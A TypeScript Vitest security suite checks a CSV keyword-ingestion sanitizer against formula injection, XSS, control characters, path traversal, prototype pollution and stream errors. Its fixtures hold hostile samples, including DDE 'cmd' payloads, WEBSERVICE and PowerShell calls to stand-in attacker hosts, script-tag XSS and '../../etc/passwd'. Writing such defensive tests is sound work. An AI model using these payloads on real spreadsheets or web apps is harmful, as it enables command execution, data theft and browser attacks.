// tests/security/csvAdversarialSanitizer.test.ts
import { describe, it, expect } from 'vitest';
import {
  sanitizeFormulaInjection,
  sanitizeXss,
  isDangerousPrototypeKey,
  sanitizeKeywordPhrase,
  coercePositiveInteger,
  validateAndSanitizeAsin,
  sanitizeFileName
} from '../../src/services/security/csvSanitizer';
import { Readable } from 'stream';
import {
  processCsvStream,
  executeBulkIngestionPipelineAsync,
  BulkFilePayload,
  BulkIngestionTelemetry,
  IngestedKeywordRecord
} from '../../src/services/csvBulkIngestionEngine';

describe('Adversarial CSV Security & Threat Neutralization Test Suite', () => {
  describe('1. CSV / Spreadsheet Formula Injection Gate', () => {
    it('neutralizes DDE and command injection payloads safely', () => {
      const payloads = [
        `=cmd|' /C calc'!A0`,
        `@SUM(1+1)*cmd`,
        `+HYPERLINK("http://evil.com")`,
        `\t=WEBSERVICE("http://attacker.com/leak")`,
        `\r=POWERSHELL("Invoke-WebRequest http://malicious.com")`,
        `|cmd|' /C calc'!A0`
      ];

      for (const payload of payloads) {
        const res = sanitizeFormulaInjection(payload);
        expect(res.neutralized).toBe(true);
        expect(res.sanitized.startsWith("'")).toBe(true);
        expect(res.sanitized).not.toContain('=cmd|');
        expect(res.sanitized).not.toContain('=WEBSERVICE');
        expect(res.sanitized).not.toContain('=HYPERLINK');
        expect(res.sanitized).not.toContain('=POWERSHELL');
      }
    });

    it('leaves standard non-formula strings untouched', () => {
      const cleanKeyword = 'berberine supplement 1200mg';
      const res = sanitizeFormulaInjection(cleanKeyword);
      expect(res.neutralized).toBe(false);
      expect(res.sanitized).toBe(cleanKeyword);
    });
  });

  describe('2. XSS & Control Character Neutralization Gate', () => {
    it('strips script tags and DOM event handlers while preserving keywords', () => {
      const testCases = [
        {
          input: "<script>alert('xss')</script> berberine powder",
          expectedKw: "berberine powder"
        },
        {
          input: "<img src=x onerror=alert(1)> organic matcha whisk",
          expectedKw: "organic matcha whisk"
        },
        {
          input: "<iframe src='javascript:alert(1)'></iframe> silicone handle grip",
          expectedKw: "silicone handle grip"
        }
      ];

      for (const tc of testCases) {
        const res = sanitizeKeywordPhrase(tc.input);
        expect(res.isInvalid).toBe(false);
        expect(res.keyword).toContain(tc.expectedKw);
        expect(res.keyword).not.toContain('<script>');
        expect(res.keyword).not.toContain('onerror=');
      }
    });

    it('decodes entity-encoded characters (e.g. &#x27;, &#x2F;, &#39;, &#47;) safely post-sanitization', () => {
      const entityStr = "men&#x27;s runner &#x2F; trail shoes &#39;heavy duty&#47;outdoor&#39;";
      const clean = sanitizeXss(entityStr);
      expect(clean).toBe("men's runner / trail shoes 'heavy duty/outdoor'");

      const kwRes = sanitizeKeywordPhrase(entityStr);
      expect(kwRes.isInvalid).toBe(false);
      expect(kwRes.keyword).toBe("men's runner / trail shoes 'heavy duty/outdoor'");
    });

    it('strips non-printable control characters [\\x00-\\x1F\\x7F-\\x9F]', () => {
      const ctrlPayload = "ergonomic\x00 tool\x07 sleeve\x1F";
      const res = sanitizeKeywordPhrase(ctrlPayload);
      expect(res.keyword).toBe("ergonomic tool sleeve");
      expect(res.neutralizedThreats.length).toBeGreaterThan(0);
    });

    it('validates ASINs strict regex ^[A-Z0-9]{10}$', () => {
      expect(validateAndSanitizeAsin("B08N5WRWNW")).toBe("B08N5WRWNW");
      expect(validateAndSanitizeAsin("INVALID_ASIN_12345")).toBeNull();
      expect(validateAndSanitizeAsin("DROP TABLE;")).toBeNull();
    });

    it('coerces positive integers with clamping for NaN and Infinity', () => {
      expect(coercePositiveInteger("120,000")).toBe(120000);
      expect(coercePositiveInteger("$18.50")).toBe(18);
      expect(coercePositiveInteger("NaN")).toBe(0);
      expect(coercePositiveInteger("Infinity")).toBe(0);
      expect(coercePositiveInteger(-500)).toBe(0);
    });
  });

  describe('3. Prototype Pollution Containment Gate', () => {
    it('detects and rejects prototype pollution keys', () => {
      expect(isDangerousPrototypeKey('__proto__')).toBe(true);
      expect(isDangerousPrototypeKey('constructor')).toBe(true);
      expect(isDangerousPrototypeKey('prototype')).toBe(true);
      expect(isDangerousPrototypeKey('__PROTO__')).toBe(true);
      expect(isDangerousPrototypeKey('keyword')).toBe(false);
      expect(isDangerousPrototypeKey('search_volume')).toBe(false);
    });
  });

  describe('3b. Filename Sanitization & Path Traversal Neutralization Gate', () => {
    it('strips path traversal sequences, XSS scripts, and formula triggers from filenames', () => {
      const pathRes = sanitizeFileName('../../etc/passwd');
      expect(pathRes).not.toContain('..');

      const winRes = sanitizeFileName('..\\..\\Windows\\System32\\config');
      expect(winRes).not.toContain('..');
      expect(winRes).toBe('config');

      const xssRes = sanitizeFileName("<script>alert('xss')</script>report.csv");
      expect(xssRes).not.toContain('<script>');
      expect(xssRes).toBe('report.csv');

      const cmdRes = sanitizeFileName("=cmd|' /C calc'!A0.csv");
      expect(cmdRes).not.toContain('=cmd|');
      expect(cmdRes.startsWith('=')).toBe(false);

      const linkRes = sanitizeFileName('+HYPERLINK("http://evil.com").csv');
      expect(linkRes).not.toContain('HYPERLINK');
      expect(linkRes.startsWith('+')).toBe(false);

      expect(sanitizeFileName(null)).toBe('uploaded_file.csv');
      expect(sanitizeFileName('')).toBe('uploaded_file.csv');
    });
  });

  describe('4. Premature Stream Termination & Readline Exception Handling', () => {
    it('gracefully handles ERR_STREAM_PREMATURE_CLOSE without throwing', async () => {
      const canonicalMap = new Map<string, IngestedKeywordRecord>();
      const telemetry: BulkIngestionTelemetry = {
        totalFiles: 1,
        totalProcessedRows: 0,
        neutralizedThreats: 0,
        uniqueKeywordsIngested: 0,
        threatDetails: []
      };

      const customStream = new Readable({
        read() {
          const err = new Error('Stream closed prematurely') as Error & { code?: string };
          err.code = 'ERR_STREAM_PREMATURE_CLOSE';
          this.destroy(err);
        }
      });

      await expect(
        processCsvStream('premature_close.csv', customStream, canonicalMap, telemetry)
      ).resolves.not.toThrow();
    });

    it('gracefully handles "readline was closed" error without throwing', async () => {
      const canonicalMap = new Map<string, IngestedKeywordRecord>();
      const telemetry: BulkIngestionTelemetry = {
        totalFiles: 1,
        totalProcessedRows: 0,
        neutralizedThreats: 0,
        uniqueKeywordsIngested: 0,
        threatDetails: []
      };

      const customStream = new Readable({
        read() {
          const err = new Error('readline was closed');
          this.destroy(err);
        }
      });

      await expect(
        processCsvStream('readline_closed.csv', customStream, canonicalMap, telemetry)
      ).resolves.not.toThrow();
    });

    it('re-throws unexpected stream errors', async () => {
      const canonicalMap = new Map<string, IngestedKeywordRecord>();
      const telemetry: BulkIngestionTelemetry = {
        totalFiles: 1,
        totalProcessedRows: 0,
        neutralizedThreats: 0,
        uniqueKeywordsIngested: 0,
        threatDetails: []
      };

      const customStream = new Readable({
        read() {
          const err = new Error('Unexpected database connection failure');
          this.destroy(err);
        }
      });

      await expect(
        processCsvStream('unexpected_error.csv', customStream, canonicalMap, telemetry)
      ).rejects.toThrow('Unexpected database connection failure');
    });
  });

  describe('5. Massive Batch Streaming Performance & Containment Test (100 Files)', () => {
    it(
      'processes 100 CSV streams with 5,000 rows each without OOM or parameter leakage',
      { timeout: 30000 },
      async () => {
        const files: BulkFilePayload[] = [];
        const totalFilesCount = 100;
        const rowsPerFile = 5000;

        // Generate 100 simulated CSV files with mixed clean and threat rows
        for (let i = 0; i < totalFilesCount; i++) {
          const lines: string[] = [];
          lines.push('Keyword Phrase,Search Volume,Search Frequency Rank (SFR),__proto__');
          for (let r = 0; r < rowsPerFile; r++) {
            if (r % 500 === 0) {
              lines.push(`=cmd|' /C calc'!A${r},${1000 + r},${r + 1},malicious_proto_val`);
            } else if (r % 250 === 0) {
              lines.push(`<script>alert('xss')</script> test keyword batch ${i} row ${r},${2000 + r},${r + 1},clean_val`);
            } else {
              lines.push(`organic stainless steel batch ${i} item ${r},${500 + r},${r + 10},clean_val`);
            }
          }
          files.push({
            name: `batch_report_${i + 1}.csv`,
            content: lines.join('\n')
          });
        }

        const startTime = Date.now();
        const result = await executeBulkIngestionPipelineAsync(files);
        const endTime = Date.now();

        expect(result.telemetry.totalFiles).toBe(100);
        expect(result.telemetry.totalProcessedRows).toBe(100 * (rowsPerFile + 1));
        expect(result.telemetry.neutralizedThreats).toBeGreaterThan(0);
        expect(result.records.length).toBeGreaterThan(0);

        // Verify zero object pollution
        const plainObj: Record<string, unknown> = {};
        expect(plainObj.polluted).toBeUndefined();

        // Assert execution completed within performance budget
        expect(endTime - startTime).toBeLessThan(30000);
      }
    );
  });
});
